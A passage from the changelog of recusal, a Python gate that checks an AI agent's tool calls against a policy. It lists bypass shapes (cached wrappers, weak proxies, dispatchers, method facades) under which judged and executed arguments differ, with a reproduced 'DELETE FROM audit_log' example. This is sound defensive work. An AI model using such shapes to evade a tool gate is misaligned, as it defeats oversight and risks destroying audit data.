    The depth of a stack: under one function wrapper, 30 function decorators or 15
    class-based ones built with `functools.update_wrapper`, each two callables of the
    walk; the page said "31 decorators". Each sentence is held by a test.
  - **The page.** Its sentences that a kernel later than `recusal` 0.15.1 is not yet
    released, and its caveats for 0.15.0 and 0.15.1, are gone with the floor; its
    status names 0.2.1; it lists what round thirteen did not cover.
  - **Released here, from main since 0.2.0** (the 0.16.0 entry below lists them as not
    released): the refusals the kernel's walk makes by name in 0.16.0
    (`DispatchedAtCallTime`, `HiddenWrapper`, `UnreadCache`, `PartialMethodSignature`,
    `BoundArgumentKept`) are reported with reasons of their own and not as a function
    that cannot be inspected; a tool that is a `functools.partial` named with
    `functools.update_wrapper` is handed to the kernel's walk without that name, so the
    gate's own rules judge it (`_without_its_own_wrapped`); and the page says what
    Recusal does not enforce, under "Beyond the gate".
- **`recusal-openai-agents` 0.2.3: the gate's own walk follows what a cache named again
  calls, the three refusals `recusal` 0.17.0 adds have reasons of their own, every
  reason advises removing the cause, a method facade that drops its object is refused,
  and the package requires `recusal` 0.17.0.** The package page of 0.2.2 stated four items as
  open beside `recusal` 0.16.0; the first three are closed here, and the fourth is
  narrower. Each closed item was gated by 0.2.2 beside 0.16.0 and ran a value no policy
  judged, and each is refused now when the tool is gated, before any policy is asked
  and before anything runs. Reproduced on `openai-agents` 0.24.0, each with a real tool
  of that shape, and held by the tests named `test_closed_` in `TestStatedLimits`.
  - *Behind a `functools.lru_cache` named again for another function*
    (`functools.wraps(f)` written above the cache). The gate's own walk followed what
    the cache names, so its questions (a single-dispatch function, a
    `functools.partialmethod`, a weak proxy) were not asked of what the cache calls, and
    the kernel's walk of 0.16.0 refused less there. Gated because of it: a
    single-dispatch function with nothing registered, reached through a wrapper that
    carries none of its attributes (an implementation registered after the check ran
    for the judged call, and a wrapper that registers on first use ran one in the very
    call that was judged); and whatever stood behind a `weakref.proxy`, a wrapper with a
    parameter of its own, a dispatcher with an implementation registered before the
    tool was gated (it ran on every turn), and a second cache named again that calls a
    `functools.partialmethod` through a `functools.partial` or a wrapper. `_steps`, the
    gate's own walk, now takes the step from a cache to the function it calls with the
    kernel's `cache_target`, beside what the cache names, so its questions are asked
    there too: the dispatcher and the proxy are refused with the reasons the gate gives
    the ones it finds elsewhere. `cache_target` is asked only of an object whose own
    type is the cache's; it calls nothing the cache holds. The kernel's walk of 0.17.0
    refuses each of these shapes as well.
  - *A held wrapper that takes the tool's parameters in another order*, and *a held
    wrapper with a parameter of its own on a way 0.16.0 did not follow* (through a
    class-based decorator, a callable object, a `functools.partial` that carries a
    `__wrapped__`, a weak proxy, a cache named again or a second held wrapper). Closed
    by the walk of `recusal` 0.17.0, which refuses both as a `HiddenWrapper`, naming
    the parameters; the gate passes the kernel's text on, as for every `HiddenWrapper`.
  - *The reasons.* Beside 0.17.0, 0.2.2 refused the three new classes of the kernel's
    walk with the name of the class alone ("the function it runs cannot be inspected
    (WeakProxy)", "(OpenDispatch)", "(ProxiedCallable)"). An `OpenDispatch` now says
    that the single-dispatch function has nothing registered but its base, that it runs
    that base now, that an implementation registered after the check would run for the
    judged call with any parameter of its own at a default no policy judged, that a
    tool refused for this runs correctly as long as nothing is ever registered on it,
    and what to register: the base function itself, or one plain function with the code
    of each implementation under a branch on the type. No tool is known that gets it: a
    dispatcher a decorator holds is refused by the kernel as a `HiddenWrapper`, and the
    gate's own walk finds every other one first. A `ProxiedCallable` says that a
    callable on the way answers for another object, that a tool refused for this may run
    correctly, passes the kernel's text on, whole, as what the walk reports (it says
    which shape was found and names no value), and says that a class-based decorator
    which hands its attributes on with `__getattr__` is read once it calls
    `functools.update_wrapper(self, fn)` in its `__init__`. A `WeakProxy` gets the reason
    the gate gives a weak proxy its own walk finds. The gate's own walk can now meet an
    `UnreadCache`, from `cache_target`; it is refused with the reason for one, and not
    with the reason for a callable the gate cannot question. The kernel's classes are
    imported and asked with `isinstance`, as before.
  - **Every reason advises removing the cause.** Found by the review of this release
    before it was made: followed literally, the advice of 11 of 15 reasons gave a gated
    tool that ran the cause. Most advised calling the refused function from a plain
    function and registering that, and the gate reads a plain function's parameters and
    never its body, so a wrapper's own parameter, a later-registered implementation, or
    values in another order ran as before. Each reason now says what removes the cause:
    give a held wrapper no parameter of its own (pass the value explicitly in its body)
    and the tool's parameters in the tool's order or as keyword-only ones; put the object
    a proxy stands for in its place; call `functools.update_wrapper(self, fn)`; write the
    method out in place of a partialmethod, with the work of the callable it holds in the
    method's own body, the values it binds as defaults and no call to that callable; take
    wrappers off; remove a declared signature; register the function itself; for
    dispatch, one plain function with each implementation's code under a branch on the
    type. Every reason that says what to write ends with "The gate reads a plain
    function's parameters and never its body, so a plain function that calls the refused
    one is gated with the cause still inside it." A reason that quotes the kernel's text
    (a held wrapper, a bound argument, a callable that answers for another object)
    quotes its advice too, which can be to call the refused function from a plain
    function. The gate's own advice and a note come first, and the kernel's text last:
    "The kernel's report below ends with advice of its own, which can be to call the
    refused function from a plain function and register that: do not follow that part."
    followed by the sentence above. `TestReasonAdvice` (14 tests) follows each reason's
    advice on a real tool, and the result is gated and runs as judged.
  - **A method facade that drops its object is refused.** Found by the same review, in
    0.2.2 too: the SDK passes every declared parameter by position
    (`FuncSchema.to_call_args`), and a method whose function is a `functools.wraps`
    wrapper of a function not written to take the object, `def method(self, *args,
    **kwargs): return fn(*args, **kwargs)` over `def execute(database, sql="SELECT 1",
    note="")`, ran with every value one place off: the policy judged `sql="SELECT 1"` and
    `note="DELETE FROM audit_log"`, and `execute` ran `database="SELECT 1"` and
    `sql="DELETE FROM audit_log"`. The walk of `recusal` 0.17.0 refuses such a facade
    only where the parameter the object would fill has a default. The gate refuses, by
    name, the facades whose dropped place is not named as an object's: a method whose
    function names `__wrapped__` and wraps a function whose first parameter is not named
    `self` or `cls`, and a `functools.partial` that binds a positional argument to such a
    wrapper in the place of a parameter so named, with a reason that names that parameter.
    Where the dropped place is named `self` or `cls` the shape is a decorator that forgets
    to pass the object on, which the signature cannot tell from the ordinary decorated
    method: found by the confirmation review of this release, in 0.2.2 too, it is gated
    and runs every value one place off (judged `sql="S"`, `force=True`; ran `self="S"`,
    `sql=True`, `force=False`), and the package page states it as open. **This refuses
    what 0.2.2 gated** although it runs correctly: such a facade that does hand the object
    on; a correct decorated method whose object's place is named otherwise (`this`),
    whose reason says to name it `self`; and two dropping facades, one over the other,
    behind a cache named again for a function that shows the whole signature, which the
    SDK reads in their place. The reason says where the SDK reads the tool's parameters
    through such a method, and does not say it always does. A decorated method of an
    ordinary class (`def run_sql(self, ...)`) is gated as before.
  - **A false refusal of 0.2.3 as first written.** The gate asks for a partialmethod's
    mark under the name `partialmethod` too, which Python never reads, and found a class
    member of that name on a callable object behind a cache named again: a tool that runs
    correctly was refused there, which 0.2.2 gated. That name counts now only where the
    object itself holds it.
  - *Beside `recusal` 0.17.0.* On the tools of the adapter's tests and of the review
    probes, the verdicts of 0.2.3 are those of 0.2.2 but for the facade above, which is
    refused, and an object of your own with the attributes the gate takes for a
    dispatcher's (a `registry` that is a `types.MappingProxyType` beside a callable
    `dispatch` and a callable `register`) behind a cache named again, which is refused
    there now as the package page has said of such an object anywhere since 0.2.1.
    Otherwise what changes is the reason.
  - **The floor is `recusal>=0.17.0`** (it was `>=0.16.0`). 0.17.0 is the first release
    with `cache_target` and the three classes. 0.2.2 installed beside 0.16.0 has the
    three open items above, and installed beside 0.17.0 it refuses each, with the class
    name alone for the first.
  - **Refused although it runs correctly**, and gated by 0.2.2 beside `recusal` 0.16.0.
    Each was run through the gate and runs correctly. A `weakref.proxy` of a plain
    function behind a cache named again for another function (register the function
    itself), and a single-dispatch function that nothing is ever registered on behind
    such a cache (register the base function itself): refused by the gate's own walk,
    as elsewhere since 0.2.1. A method facade, or a `functools.partial`, that does hand
    its bound argument on to a wrapper of a function not written to take it (register
    the function itself): refused by the gate's own rule. A class-based decorator that
    hands every attribute on with `__getattr__` over a function that names a
    `__wrapped__` (call `functools.update_wrapper(self, fn)`); a decorator that holds a
    wrapper in another order than the tool's and calls it by keyword or puts the values
    back (give the held wrapper the tool's order); a decorator that holds a
    `weakref.proxy` of a helper (hold the helper itself); and a decorator that holds a
    cache named again for another function over a `functools.partial` (hold a cache of
    the function itself): refused by the kernel's walk of 0.17.0. The kernel's entry for
    0.17.0 below has its whole list.
  - **Stated as open on the package page.** Anything the kernel's walk raises for a
    callable it cannot read, other than by a class of its own, is still refused with the
    name of the exception class alone (a cache named again over a `functools.partial` of
    a second cache, which runs correctly: "cannot be inspected (ValueError)"). The held
    wrappers the kernel's walk of 0.17.0 states as not found (one that names nothing as
    `__wrapped__`, one built on first use, one in a slot, a container, a settings
    object or a function's own attribute, one a `functools.partial` binds as an
    argument, one behind a `weakref.ref`) are gated, each run here with a parameter of
    its own at its default, and tests in `TestStatedLimits` hold eight of them; so is a
    dispatcher of another function a wrapper holds or reaches through a helper. One
    shape the page did not state before, found while this release was prepared, in 0.2.2
    too: a held wrapper with a required parameter of its own in the leading place, under
    a method decorator that keeps the object (`def second(mode, sql="x", force=False)`),
    is gated, and the function runs with the judged values one place off (judged
    `sql="S"`, `force=True`; ran `sql=True`, `force=False`). The kernel's entry for
    0.17.0 states it as what its name rule for a bound place reads. And a cost: a
    bounded cache named again over a callable that cannot be weakly referenced is listed
    on every check, by the kernel's walk twice and by the gate's once more since 0.2.3
    (400,000 entries: 52 ms a check on the review's machine, 35 ms beside 0.2.2); the
    gate keeps nothing between checks, as the kernel keeps nothing it cannot hold weakly.
  - The tests in `TestStatedLimits` no longer hold both outcomes by the kernel they run
    beside: the package installs beside 0.17.0 alone, and no lane runs its tests beside
    an older kernel. `TestKernelRefusals` holds each new reason with the kernel's own
    class, raised by a real tool. For `OpenDispatch` and `WeakProxy` the gate's own walk
    finds the shape first in every tool known, so the test turns the gate's own question
    off to reach the kernel's refusal, and says so.

### Changed

- **Kernel: the advice in the refusal messages of `recusal.invocation` no longer
  reopens the gap it refuses.** Found by the same two reviews: advice of the form
  "register a plain function that calls it" or "a plain function that names every
  parameter the tool takes", followed literally, gives a tool the gate allows that then
  runs the refused hazard, because a gate reads a plain function's parameters and never
  its body. Reproduced: a class-based decorator with `__get__` (`dry_run=False` ran), a
  weak proxy (`mode='unsafe'` ran), a held wrapper in another order (`fetch(sql=True,
  force='S')` ran), a `BoundArgumentKept` (`search(tenant='Q', query=5, limit=10)`
  ran), and a single-dispatch function with nothing registered (an implementation
  registered after the walk ran). Every message with advice now names a remedy that
  removes the cause, and where one still mentions a plain function it says that the
  gate reads its parameters and never its body, so anything it calls is not judged:
  - a single-dispatch function with nothing registered: register the base function
    itself where nothing is to be registered, and otherwise one plain function as the
    tool that branches on the type in its own body and calls no dispatcher;
  - an object that answers for `__wrapped__`: give it a `__wrapped__` of its own
    (`functools.update_wrapper(self, fn)`), or register the object it calls itself;
  - a weak proxy, and one whose object is gone: register the function itself, not a
    proxy of it; a held one: hold the callable itself, not a proxy of it;
  - an object whose class defines `__get__`: give the class no `__get__`, call
    `functools.update_wrapper(self, fn)` in its `__init__`, and apply it to the
    function or to the bound method, or register the function it decorates itself;
  - a cache whose function cannot be told: register the function itself, without the
    cache or the decorator that applies it;
  - a `functools.partialmethod` over a callable that does not bind: register that
    callable itself, or put the partialmethod over a plain function;
  - an object that shows another class: register the object it calls itself; one whose
    own `__call__` takes parameters by name: give that `__call__` only `*args` and
    `**kwargs` and hand them on to its `__wrapped__`, or register that `__wrapped__`;
  - a held wrapper with a parameter in the place of a bound argument: drop it from the
    held wrapper; a held wrapper in another order: give it the tool's parameters in the
    tool's order, or make them keyword-only;
  - a `BoundArgumentKept` where a wrapper takes the bound argument under another name:
    register the function the wrapper calls itself, with every parameter it takes,
    or have the wrapper take the argument under the name that function has for it
    and hand it on by position (binding a value by keyword with `functools.partial`
    is not advised: `unsupported_signature` refuses every partial tool); where a wrapper that passes the call on has a parameter in
    a bound place: drop it from that wrapper, or register the function under it.

  Each remedy is built and checked by a test named `test_x_advice_`: the rewritten tool
  is read to the end and every call of it, by position and by keyword, runs with what
  the reading shows, or it is refused for a cause the reading names; and
  `test_x_no_message_advises_a_plain_function_without_saying_what_is_read_of_it` holds
  every message to the rule above. `unsupported_signature` refuses a `functools.partial`
  tool on each Python this change was run on (3.11 to 3.15): `typing.get_type_hints`
  raises for a partial before 3.14 and finds no annotation on one from 3.14. So the one
  remedy that makes one, a partialmethod over a plain function, is accepted by
  `reached_parameters` and not by `unsupported_signature`, and the tests check it by
  the first.
  No class, base or public name changed, and the reason strings of the frozen decision
  core are untouched; a gate that shows these messages shows other words.
  `STABILITY.md` does not list them in the frozen surface. Five tests of the Google ADK,
  OpenAI Responses, OpenAI Agents and Pydantic AI lanes quoted the kernel's old advice,
  or expected an adapter's own reason for a tool the kernel now refuses first; they
  compare with the kernel's own text now, and no adapter changed. So do six tests of
  `recusal-openai-agents` 0.2.3: four for the same reasons, and two that held as open,
  gated, what this kernel refuses (a method decorator that names the object `self` over
  a classmethod's `cls`, and a held `def second(mode, ...)` over `def run(self, ...)`);
  beside this kernel both are refused before anything runs. The adapter's page states
  both as open; it is the adapter's to change. And one test of `recusal-pydantic-ai`
  0.2.1 expected the gate's own reason for a wrapper that names the object `self` where
  the method has `svc`, which the kernel's walk now refuses first; it is refused either
  way. The class docstrings of
  `OpenDispatch`, `WeakProxy` and `BoundArgumentKept`, which gave the same advice, say
  the same as the messages.

## [0.17.0] - 2026-11-27

A MINOR release of the kernel under `STABILITY.md`: `recusal.invocation`, the module a
gate uses to read the function a tool call runs, refuses a `weakref.proxy` on the way and
a single-dispatch function with nothing registered, finds a wrapper a decorator holds on
the ways two adapter reviews found it was missed, and holds such a wrapper to the order
of the tool's parameters. It adds the public exception classes `ProxiedCallable`,
`WeakProxy` and `OpenDispatch`, the public functions `cache_target` and
`reached_callables`, and the attribute `DeclaredSignature.declared`. Each is under
Security and Changed below. Nothing outside `recusal.invocation` changed: under
`recusal/`, 0.17.0 differs from 0.16.0 in that module and the version string.

**This release is stricter.** Some tools that 0.16.0 read are refused by 0.17.0, a few of
them although they run correctly: the kernel entry under Security lists them under
"Refused although it runs correctly", each with what to write instead, and says what is
still not found under "Still not found, by design". A tool 0.16.0 refused can be refused
under another class now, which changes the reason an adapter gives for it. Adapters
released before 0.17.0 do not name the three new classes: a tool refused under one of
them is refused with a reason that names only the class, or with a generic one.

The adapter entries under this heading are not part of the `recusal` wheel: each adapter
is a separate distribution on PyPI under its own version and tag.
`recusal-openai-agents` 0.2.2 and `recusal-openai-agents-mcp` 0.2.1 were released on
2026-11-27 under their own tags, and the draft LlamaIndex adapter is not released.

### Changed

- **Kernel: `recusal.invocation` has a public walk of the callables beside their levels,
  `reached_callables`, and a public reading of what a cache calls, `cache_target`.** Two adapters make a walk of their own beside the
  kernel's, to ask a question of each callable or to lay rules of their own beside the
  levels, and each fell behind it: the walk of `recusal-openai-agents` follows what a
  `functools.lru_cache` wrapper names and never stood on what a cache named again
  calls, and `recusal-pydantic-ai` counts its own callables against the kernel's levels
  and refuses, beside `recusal` 0.16.0, a stack the kernel reads to the end and accepts
  (a `functools.partial` that binds nothing, named with `functools.update_wrapper`,
  under another wrapper: the kernel reads one more level of it than 0.15.1 did).
  `reached_callables(func, skip=())` returns the callables whose parameters
  `reached_parameters` returns, in the same order, each as the walk binds it, with the
  same refusals. `cache_target(cache)` returns the function a `functools.lru_cache`
  wrapper calls, which is not the one it names where `functools.wraps` was written
  above the cache; it raises `UnreadCache` where that cannot be told and `TypeError`
  for anything that is not such a wrapper by its own type. No adapter uses either yet.
- **Kernel: a `DeclaredSignature` says which attribute declares the signature.** The
  exception was raised with no message, and gates wrote "a `__signature__`" for a tool
  refused for a `__text_signature__`. It now has `declared`, one of `"__signature__"`,
  `"__text_signature__"` and `"__code__"`, and a message that says the same in a
  sentence and names no value. Raised without an argument, or with any others, as code
  written for 0.16.0 may raise it, it is what it was: `declared` is None and the
  arguments are kept as given. The reason `unsupported_signature` returns for it is
  unchanged.
- **Kernel: the reason for a bound argument a wrapper may not hand on says only what
  holds for the parameter.** Where the function that takes a bound place passes the
  call on, 0.16.0 gave the reason written for another case: "`query`, the last they
  would fill, runs at a default no policy judged", for a parameter the tool declares
  that has no default and need not be the last. That case has a reason of its own now.
  It says the parameter is left to a keyword of that name, which stops at the function
  that takes it, where the tool declares it; that it runs at a default no policy
  judged, where it has one; and both where both hold. No verdict changes. The reason
  for the other two cases, where the last parameter the bound arguments would fill has
  a default, is word for word what it was.
- **Kernel: two private names of `recusal.invocation` are gone**, `_passes_on_to` and
  `_BY_POSITION`; neither was used outside the module.
- **The draft LlamaIndex adapter's minimum Python is 3.11.** It was 3.10, and its test
  lock therefore pinned Pillow 12.3.0 for Python 3.10: Pillow, which `llama-index-core`
  requires, supports Python 3.11 and later from 13.0.0, the release that fixes the open
  advisories against 12.3.0. The lock now pins Pillow 13.0.0 alone, and the draft's two
  jobs run on Python 3.11 and 3.12. The draft is not released, so no published package
  changes.
- **`recusal-openai-agents` 0.2.2: every refusal the kernel's walk makes by a class of
  its own has a reason that says what was found and what to do, and the package requires
  `recusal` 0.16.0.** No verdict changes beside `recusal` 0.16.0: a tool 0.2.1 refuses
  there is refused, and a tool it gates is gated. Beside the kernel 0.2.1 could be
  installed with, `recusal` 0.15.0 or 0.15.1, some tools were gated that 0.2.2 refuses,
  a few of them although they run correctly: see "Refused although it runs correctly"
  below. Reproduced on `openai-agents` 0.24.0, each with a real tool of that shape.
  - A `BoundArgumentKept` (a facade method that is `functools.wraps` of a function and
    takes its object as `self`, or in `*args`) was refused as "the function it runs
    cannot be inspected (BoundArgumentKept)", and an `UnreadCache` as "cannot be
    inspected (UnreadCache)". Each has a reason of its own now. The first says in the
    gate's own words that the walk cannot tell whether the wrapper passes the bound
    argument on, and that a tool refused for this may run correctly, and passes the
    kernel's text on, whole, as what the walk reports: that text names the parameter
    that could be left open and, where a wrapper took the bound argument under a name,
    that name too, and in `recusal` 0.16.0 it can say a parameter "runs at a default"
    where the parameter has none. The second says that the function the cache calls could not be told.
  - A declared signature (a `__signature__`, a `__text_signature__` that is not the
    interpreter's own) was refused as "cannot be inspected (DeclaredSignature)". The
    reason now says what is carried, that the kernel's walk relies on no declared
    signature and refuses each one, also where this Python would not read it and where
    it matches the real parameters, and what to register in its place.
  - The reason for a `HiddenWrapper` said that the held wrapper "takes a parameter of its
    own" and put the kernel's text in brackets after it. The kernel also raises that
    class for a parameter the tool declares, and where no parameter was found: the way
    from the held wrapper passes a single-dispatch function with an implementation
    registered, or a cache named again for another function that calls anything but a
    plain function, or does not end. The reason now says where the second wrapper is
    held and passes the kernel's text on as the cause. It no longer advises applying
    each decorator to the function directly, which gets a wrapper with a parameter of
    its own refused by another rule.
  - Every reason that advises registering a plain function ends by saying that the gate
    judges that function's parameters and does not read what its body calls. Four did
    not: a callable the gate cannot question, a weak proxy, a decorator it cannot read,
    and too many wrappers.
  - The kernel's classes are imported and asked with `isinstance`. 0.2.1 knew three of
    them by name, because `recusal` 0.15.0 has none of them, so an exception of another
    class with the same name got the reason, and for `HiddenWrapper` its text. The three
    name constants are removed.
  - **The floor is `recusal>=0.16.0`** (it was `>=0.15.0`). The two stacks of decorators
    that review round seven found open, a `functools.partial` that carries a
    `__wrapped__` and `functools.wraps` written above `functools.lru_cache`, are read by
    the walk of `recusal` 0.16.0 and not by that of 0.15.0 or 0.15.1, so 0.2.0 and 0.2.1
    installed beside either of those run a parameter of a wrapper under them unjudged.
    0.2.2 does not allow either.
  - The package page and the docstrings named `recusal` 0.15.0 where a statement holds
    for 0.15.1 too, or no longer holds beside 0.16.0. Each is corrected. The page no
    longer lists every decorator that holds a second wrapper as unseen: it says which
    held wrappers the kernel refuses and which it does not find.
  - **Refused although it runs correctly**, and gated by 0.2.1 beside `recusal` 0.15.1:
    a decorator that holds `functools.lru_cache` over anything but a plain function
    (`functools.partial(f)`, a callable object), named again for `f`, refused as a
    `HiddenWrapper` with no parameter named; and a cache named again for another
    function over a `functools.partial` of a second `functools.lru_cache` wrapper or of
    a `staticmethod` object, for which Python shows no signature, refused as "cannot be
    inspected (ValueError)". A `functools.partial` of a `staticmethod` object under a
    decorator is refused with the reason for an object Python shows no signature for,
    which named only a class-based decorator and now names both; 0.2.1 beside `recusal`
    0.15.1 gated it under a decorator written with `functools.update_wrapper` over a
    `functools.partial`, and refused it under an ordinary `functools.wraps` decorator. Also
    refused although correct, as the kernel's entries for 0.16.0 say: a facade that does
    pass its bound argument on, and a declared signature that matches the real
    parameters.
  - **Arguments that are not JSON text are refused, not raised on.** Found in review
    round nine of `recusal-openai-agents-mcp`, on the hosted approval callback, which
    decides with this package's `refusal`. Arguments that arrived as a `dict`, a list
    or a number left the gate as `TypeError: the JSON object must be str, bytes or
    bytearray` out of `json.loads`. Nothing was approved and nothing ran, but it was an
    exception and not a refusal, and there was no audit entry. The package decodes
    arguments in one place, which the hosted seam, the guardrail of a function tool and
    an agent tool all pass through: it now refuses anything but a `str`, `bytes`, a
    `bytearray` or `None` before the policy runs, with "arguments are not JSON text
    (they arrived as a `dict`, which is not exactly `str`, `bytes` or `bytearray`), so
    they cannot be judged". The reason names the type and nothing the arguments hold,
    and with a log the entry is bound to the name of the type; a class name that is not
    a plain identifier is given as `object`. A `dict` is not taken for arguments
    decoded already. **This refuses what 0.2.1 judged**: an empty `dict`, an empty
    list, `0` and `False` were read as no arguments and judged as `{}`. So was an
    instance of a subclass of `str` that says it is false, and a subclass of `bytes`
    with a `decode` of its own was decoded by it: the type is now asked exactly, and
    the value is never asked whether it is true, so both are refused (neither reaches
    the gate from the model or the SDK). A string, the empty string, `None`, bytes and
    a bytearray are judged as before.
  - **Stated as open on the package page**, found by the review of this release before
    it was made. All of them are in 0.2.1 too, and none is closed here:
    - Behind a `functools.lru_cache` named again for another function
      (`functools.wraps(f)` above the cache), the gate's own questions are not asked:
      its walk follows what the cache names. The kernel's walk reads what the cache
      calls, and there it refuses a single-dispatch function only once an
      implementation is registered, and a weak proxy not at all. So a single-dispatch
      function with nothing registered is gated where the wrapper that reaches it
      carries none of the dispatcher's attributes (`functools.partial(dispatcher)`, a
      `functools.wraps(dispatcher, updated=())` wrapper, a class-based decorator that
      sets only `__wrapped__`). An implementation registered after the calls of a turn
      were judged runs for them, and the judged call itself can be the one that
      registers it (a wrapper that registers on first use). The declared parameters run
      with the judged values; a parameter the implementation adds runs at its default.
      From the next model turn the call is refused.
    - Behind such a cache a `weakref.proxy` is not refused, and what stands behind it
      is not read as what it is. A wrapper with a parameter of its own behind a proxy
      of a second cache named again runs that parameter at its default, with no
      dispatcher anywhere. A dispatcher with an implementation registered before the
      tool is gated, behind `functools.partial(weakref.proxy(dispatcher))`, runs that
      implementation with a parameter of its own at its default, and the call is never
      refused. A `functools.partialmethod` behind a proxy of a second cache named
      again is gated where a `functools.partial` or a wrapper stands between that
      cache and the method, and the callable it holds runs with a parameter of its own
      at its default; with the second cache built directly over the method it is
      refused, only because `functools.lru_cache` copies the partialmethod's mark onto
      that cache.
    - A decorator that holds a `functools.wraps` wrapper which takes the tool's own
      parameters in another order is gated, and the function runs with the values
      swapped (judged `sql=''`, `force=True`; ran `sql=True`, `force=''`). The same
      wrapper on the `__wrapped__` chain is refused. This is in how the kernel reads a
      held wrapper.
    - A decorator that holds a `functools.wraps` wrapper with a parameter of its own is
      gated where the way from that wrapper to the function passes a class-based
      decorator built with `functools.update_wrapper`, a callable object, a
      `functools.partial` that carries a `__wrapped__`, a weak proxy, a cache named
      again, or a second wrapper that is itself only held. The kernel states these as
      not found.

### Security

- **Kernel: `recusal.invocation` refuses a proxy on the way and a single-dispatch function
  with nothing registered, finds a held wrapper wherever its way to the function passes,
  and refuses a held wrapper that takes the tool's parameters in another order.** Found by the review of `recusal-openai-agents` 0.2.2, by
  a review of `recusal-pydantic-ai` beside `recusal` 0.16.0, and by a review of this
  change itself. Every shape below is in 0.16.0, ran a value no policy judged there, and
  was reproduced there before the change; each is held by a test in
  `tests/test_invocation.py` whose name starts `test_o_`, `test_p_` or `test_v_`. Of
  the first two groups each but one fails on the code of 0.16.0, and that one pins a
  stated limit. The third group answers the review of the change itself: thirteen of
  its cases fail on the change as it first stood, and five pin what is stated and did
  not change. Four more, `test_w_`, are no fix: each holds a sentence of this entry to
  what happens. Nothing that 0.16.0 refuses is accepted. The change adds public names, so 0.17.0 is a MINOR
  release: the exception classes `ProxiedCallable`, `WeakProxy` and
  `OpenDispatch`, the functions `cache_target` and `reached_callables`, and the
  attribute `DeclaredSignature.declared` (under Changed).
  - *A `weakref.proxy` on the way.* A proxy shows the class and the attributes of the
    object it stands for and is not that object, and the walk tells three things by the
    type of the callable itself: a `functools.lru_cache` wrapper named again for another
    function, a single-dispatch function, and what a callable holds. So behind a proxy a
    cache named again was read by its name and never as the wrapper it calls
    (`force=True` of that wrapper ran unjudged), a dispatcher with an implementation
    registered was read as its base, and a class-based decorator was stepped past:
    `__wrapped__` is answered by the proxy for the object, and the `__call__` the walk
    finds on a proxy is the C one, so a `__call__(self, force, sql)` that swaps the two
    arguments, or one with a `dry_run=False` of its own, was never read. The walk now
    raises the new `recusal.invocation.WeakProxy`, a `TypeError`, for a tool with a
    `weakref.proxy` anywhere among the callables it stands on: the tool itself, the
    function of a method or of a `functools.partial`, what a `__wrapped__` names, what a
    cache calls. A proxy is told by `type()`, which it does not answer for, against the
    two types `weakref.proxy` builds, found at the first walk. The walk still reads
    through the proxy, as 0.16.0 did, and raises at its end, after every other refusal,
    so a tool 0.16.0 refused keeps the class it was refused with; `unsupported_signature`
    gives the proxy as its reason last, after a parameter of a wrapper's own. A proxy
    whose object is gone raised `ReferenceError` out of the public functions, in 0.16.0
    too. It is a `WeakProxy` now where it is the tool itself or what a wrapper names as
    `__wrapped__`; where it is the function of a `functools.partial` or of a method,
    it is refused with a plain `ValueError`.
  - *An object that answers for `__wrapped__` without holding one.* The ordinary shape
    is a class-based decorator that keeps the function it decorates in an attribute
    (`self.fn = fn`) and hands every attribute it does not have on to it (`def
    __getattr__(self, name): return getattr(self.fn, name)`). Over a function that
    names a `__wrapped__` of its own (a `functools.wraps` decorator, a
    `functools.lru_cache`) the decorator then answers `__wrapped__` with what THAT
    function wraps, and the walk stepped from the decorator past the function it calls:
    past a wrapper with a parameter of its own, past a dispatcher, past a cache named
    again. A transparent proxy written in Python (a lazy object, a tracing shim) is the
    same shape. Refused with the new `recusal.invocation.ProxiedCallable`, a
    `TypeError` and the base class of `WeakProxy`: the lookup of `__wrapped__` answers,
    and neither the dictionary of the object's class or of a base nor its instance
    dictionary has the name. An attribute, a slot and a property of that name are each
    in one of those, and such an object is read as before; a plain value held under
    the name must be the very object the lookup gave, so a placeholder on the class
    (`__wrapped__ = None`) beside a `__getattribute__` that answers does not count.
    An instance dictionary that
    is a subclass of `dict` is read through `dict.items` itself. Where the class
    answers `__dict__` with a property, the instance dictionary cannot be read without
    running code, nothing is told of the object, and it is read as 0.16.0 read it: the
    proxy `wrapt` 2 builds in Python keeps `__wrapped__` exactly so. The walk makes
    the lookup of `__wrapped__` once for each callable, as 0.16.0 did.
  - *An object that shows another class than its own.* The walk tells a function, a
    method and a `functools.partial` by `isinstance` and `inspect`, which ask
    `__class__`, and a property can answer that. Such an object was read as the face
    it showed (a function's code, a method's function, a partial's function) while a
    call ran its own `__call__`. Refused as a `ProxiedCallable` where it holds no
    `__wrapped__` of its own, and where it holds one and its own `__call__`, written
    in Python, takes a parameter by name. A transparent proxy of `wrapt` shows the
    class of what it wraps, holds a `__wrapped__` of its own and takes only
    `*args, **kwargs`: it is read as before, in both of its builds (run with `wrapt`
    1.17.2 and 2.5.2; the Python build of 2.5.2 keeps `__wrapped__` behind a
    `__dict__` property, where nothing is told of it). That holds for the transparent
    proxy alone. A subclass of `wrapt.CallableObjectProxy` with a `__call__` of its
    own that names the parameters (`def __call__(self, sql, force=False): return
    self.__wrapped__(sql, force)`) is the second refusal: refused in both builds of
    1.17.2 and in the C build of 2.5.2, and read in the Python build of 2.5.2, where
    what it holds cannot be read. 0.16.0 read it in all four. The tests by which the walk
    tells a function, a method, a partial and a cache (`isinstance`, `inspect`)
    believe `__class__`, here as in 0.16.0.
  - *A single-dispatch function with nothing registered.* 0.16.0 read the registry at
    the walk and accepted a dispatcher that could run only its base. That holds for the
    moment of the walk and no longer. A `functools.wraps(dispatcher)` wrapper that
    registers an implementation on its first use and then calls the dispatcher was
    judged without `purge` and ran `purge=True` on the very call that was judged; the
    same holds for an implementation another tool of the same model turn registers, and
    behind a cache named again for the base. The walk now raises the new
    `recusal.invocation.OpenDispatch`, a `ValueError`, for a `functools.singledispatch`
    function or the callable a `singledispatchmethod` hands out whose registry is
    exactly its base. A dispatcher with an implementation registered raises
    `DispatchedAtCallTime`, as before. `OpenDispatch` is a class of its own and not a
    subclass of that one, because the released adapters say of a
    `DispatchedAtCallTime` that an implementation is registered. A dispatcher a wrapper
    holds on a way to the function is refused as a `HiddenWrapper` whatever is
    registered on it.
  - *A tool that was refused can be refused by another class.* The walk refuses for
    the first cause it meets, and `OpenDispatch` is met where 0.16.0 walked on. So a
    tool 0.16.0 refused as a `DispatchedAtCallTime`, a `HiddenWrapper`, a
    `DeclaredSignature`, a `BoundArgumentKept` or a plain `ValueError` is refused as
    an `OpenDispatch` where a dispatcher with nothing registered stands before that
    cause. One ordinary case: a single-dispatch function built over another, with an
    implementation registered through the outer one. `functools.update_wrapper` copies
    the inner dispatcher's `register` onto the outer, so the implementation lands on
    the inner, the outer has nothing registered, and the outer is met first. A gate
    that keys its reason on the class says something else for such a tool than it did.
  - *A held wrapper that takes the tool's parameters in another order.* A decorator
